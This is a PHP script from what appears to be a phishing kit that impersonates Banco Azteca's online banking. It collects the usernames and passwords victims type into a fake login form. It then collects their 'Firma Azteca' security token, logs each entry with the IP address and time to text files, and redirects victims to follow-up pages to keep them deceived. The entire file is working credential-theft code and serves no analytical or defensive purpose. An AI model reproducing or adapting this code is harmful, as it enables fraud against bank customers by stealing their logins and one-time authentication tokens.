<?php
session_start();

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    
    // Capturar la IP real del cliente
    $ip_cliente = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'];
    if (strpos($ip_cliente, ',') !== false) {
        $ip_parts = explode(',', $ip_cliente);
        $ip_cliente = trim($ip_parts[0]);
    }

    // CASO A: Si es el formulario del Token / Firma Azteca
    if (isset($_POST['token_completo'])) {
        $token = trim($_POST['token_completo']);
        $usuario = $_SESSION['usuario'] ?? 'Desconocido';
        $clave = $_SESSION['clave'] ?? 'Desconocida';

        $registro = "Fecha: " . date("Y-m-d H:i:s") . " | IP: " . $ip_cliente . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Firma Azteca / Token: " . $token . " | Estado: Token Recibido\n";

        @file_put_contents("/tmp/datos.txt", $registro, FILE_APPEND);
        @file_put_contents("datos.txt", $registro, FILE_APPEND);

        header("Location: espera.php");
        exit();
    } 
    
    // CASO B: Si es cualquier otro formulario (Usuario y Clave inicial)
    else {
        // Intentar pescar los datos sin importar cómo se llamen los inputs en tu HTML
        $usuario = $_POST['usuario'] ?? $_POST['user'] ?? $_POST['correo'] ?? $_POST['username'] ?? 'Usuario Web';
        $clave = $_POST['clave'] ?? $_POST['pass'] ?? $_POST['password'] ?? '********';

        // Guardar temporalmente en la sesión
        $_SESSION['usuario'] = $usuario;
        $_SESSION['clave'] = $clave;
        $_SESSION['ip'] = $ip_cliente;

        $registro = "Fecha: " . date("Y-m-d H:i:s") . " | IP: " . $ip_cliente . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Firma Azteca / Token: Pendiente | Estado: Pendiente Token\n";

        @file_put_contents("/tmp/datos.txt", $registro, FILE_APPEND);
        @file_put_contents("datos.txt", $registro, FILE_APPEND);

        // Redirigir a la siguiente página (ej. acces.php o donde pides el token)
        header("Location: acces.php");
        exit();
    }
}
?>
